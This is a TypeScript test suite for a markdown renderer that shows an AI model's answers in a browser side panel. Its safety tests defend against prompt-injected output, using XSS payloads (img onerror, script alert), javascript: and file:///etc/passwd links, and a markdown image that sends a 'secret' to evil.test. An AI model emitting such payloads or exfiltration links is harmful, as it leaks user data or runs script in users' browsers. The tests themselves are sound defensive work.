/**
 * The answer renderer. The model's words can be steered by the page it read,
 * so the security tests matter as much as the formatting ones: no markup from
 * the source ever becomes markup, no scheme but http(s) and mailto is linked,
 * and no image is ever fetched.
 */
import { test, describe, afterEach } from 'node:test';
import assert from 'node:assert/strict';
import { renderMarkdown, type MarkdownOptions } from '../src/sidepanel/markdown.ts';
import { withDom, type DomHandle } from './helpers/dom.ts';
import { present } from './helpers/present.ts';

let handle: DomHandle | null = null;
afterEach(() => {
  handle?.restore();
  handle = null;
});

function render(source: string, options: MarkdownOptions = {}): HTMLElement {
  handle = withDom('<html><body><div id="out"></div></body></html>');
  const out = present(handle.document.getElementById('out'), '#out');
  renderMarkdown(out, source, options);
  return out;
}

const tags = (root: Element) => [...root.children].map((el) => el.tagName.toLowerCase());

describe('renderMarkdown blocks', () => {
  test('paragraphs keep single line breaks, and headings are scaled down for the panel', () => {
    const out = render('# Title\n\nFirst line\nsecond line\n\nNext paragraph');
    assert.deepEqual(tags(out), ['h3', 'p', 'p']);
    assert.equal(out.querySelector('h3')?.textContent, 'Title');
    assert.equal(out.querySelectorAll('p')[0]?.querySelectorAll('br').length, 1);
  });

  test('lists nest by indentation and ordered lists keep their start', () => {
    const out = render('- one\n  - one a\n  - one b\n- two\n\n3. three\n4. four');
    assert.deepEqual(tags(out), ['ul', 'ol']);
    const outer = present(out.querySelector('ul'), 'ul');
    assert.equal(outer.children.length, 2);
    assert.equal(outer.querySelector('ul')?.children.length, 2, 'the indented items are nested');
    assert.equal(out.querySelector('ol')?.getAttribute('start'), '3');
  });

  test('a heading right under a list is not swallowed into the last item', () => {
    const out = render('- a\n- b\n## After');
    assert.deepEqual(tags(out), ['ul', 'h4']);
  });

  test('code blocks are literal, including while the closing fence is still streaming', () => {
    const closed = render('```js\nconst a = **not bold** && [x](https://e.test)\n```\nafter');
    assert.deepEqual(tags(closed), ['pre', 'p']);
    assert.equal(closed.querySelector('code')?.textContent, 'const a = **not bold** && [x](https://e.test)');
    assert.equal(closed.querySelector('code a, code strong'), null);

    const open = render('```\nhalf a block');
    assert.equal(open.querySelector('code')?.textContent, 'half a block');
  });

  test('tables, quotes and rules', () => {
    const out = render('| Fare | Price |\n| --- | ---: |\n| Basic | $89 |\n| Main | $129 |\n\n> quoted **text**\n\n---');
    assert.deepEqual(tags(out), ['div', 'blockquote', 'hr']);
    assert.deepEqual([...out.querySelectorAll('th')].map((th) => th.textContent), ['Fare', 'Price']);
    assert.deepEqual([...out.querySelectorAll('td')].map((td) => td.textContent), ['Basic', '$89', 'Main', '$129']);
    assert.equal(out.querySelector('blockquote strong')?.textContent, 'text');
  });
});

describe('renderMarkdown inline', () => {
  test('code, bold, italic and strikethrough', () => {
    const out = render('Use `npm test`, **bold**, *italic*, _also_, ~~gone~~.');
    assert.equal(out.querySelector('code')?.textContent, 'npm test');
    assert.equal(out.querySelector('strong')?.textContent, 'bold');
    assert.deepEqual([...out.querySelectorAll('em')].map((em) => em.textContent), ['italic', 'also']);
    assert.equal(out.querySelector('del')?.textContent, 'gone');
  });

  test('leaves snake_case and arithmetic alone', () => {
    const out = render('call get_page_text and compute 2 * 3 * 4');
    assert.equal(out.querySelector('em'), null);
    assert.equal(out.textContent, 'call get_page_text and compute 2 * 3 * 4');
  });

  test('links open in a new tab without an opener, and bare URLs are linked without trailing punctuation', () => {
    const out = render('See [the fare page](https://air.test/fares) or https://air.test/deals.');
    const [named, bare] = [...out.querySelectorAll('a')];
    assert.equal(named?.getAttribute('href'), 'https://air.test/fares');
    assert.equal(named?.textContent, 'the fare page');
    assert.equal(named?.getAttribute('target'), '_blank');
    assert.equal(named?.getAttribute('rel'), 'noopener noreferrer');
    assert.equal(bare?.getAttribute('href'), 'https://air.test/deals');
    assert.ok(out.textContent?.endsWith('deals.'), 'the full stop stays as text');
  });
});

describe('renderMarkdown safety', () => {
  test('markup in the source stays text', () => {
    const out = render('<img src=x onerror="alert(1)"> and <script>alert(2)</script> and <a href="https://e.test">x</a>');
    assert.equal(out.querySelector('img, script'), null);
    // The URL inside it is linked like any bare URL; the anchor itself stays text.
    assert.ok(![...out.querySelectorAll('a')].some((a) => a.textContent === 'x'), 'an HTML anchor in the source is not an anchor');
    assert.match(out.textContent ?? '', /<img src=x onerror="alert\(1\)">/);
    assert.match(out.textContent ?? '', /<a href="https:\/\/e\.test">x<\/a>/);
  });

  test('only http(s) and mailto are linked', () => {
    const out = render('[a](javascript:alert(1)) [b](data:text/html,hi) [c](chrome://settings) [d](mailto:me@e.test) [e](file:///etc/passwd)');
    const hrefs = [...out.querySelectorAll('a')].map((a) => a.getAttribute('href'));
    assert.deepEqual(hrefs, ['mailto:me@e.test']);
    assert.match(out.textContent ?? '', /\[a\]\(javascript:alert\(1\)\)/, 'a refused link is shown as written');
  });

  test('images are never fetched, only linked', () => {
    const out = render('![tracking pixel](https://evil.test/collect?secret=1)');
    assert.equal(out.querySelector('img'), null);
    const a = present(out.querySelector('a'), 'the link that replaces the image');
    assert.equal(a.getAttribute('href'), 'https://evil.test/collect?secret=1');
    assert.equal(a.textContent, 'tracking pixel');
  });
});

describe('video timestamps', () => {
  test('become buttons that seek when the answer came from a video', () => {
    const seeks: number[] = [];
    const out = render('Calibration starts at [4:10] and ends at [1:02:03].', { onSeek: (s) => seeks.push(s) });
    const buttons = [...out.querySelectorAll('button.ts')] as HTMLButtonElement[];
    assert.deepEqual(buttons.map((b) => b.textContent), ['4:10', '1:02:03']);
    buttons.forEach((b) => b.click());
    assert.deepEqual(seeks, [250, 3723]);
  });

  test('stay text otherwise', () => {
    const out = render('At [4:10].');
    assert.equal(out.querySelector('button'), null);
    assert.equal(out.textContent, 'At [4:10].');
  });
});
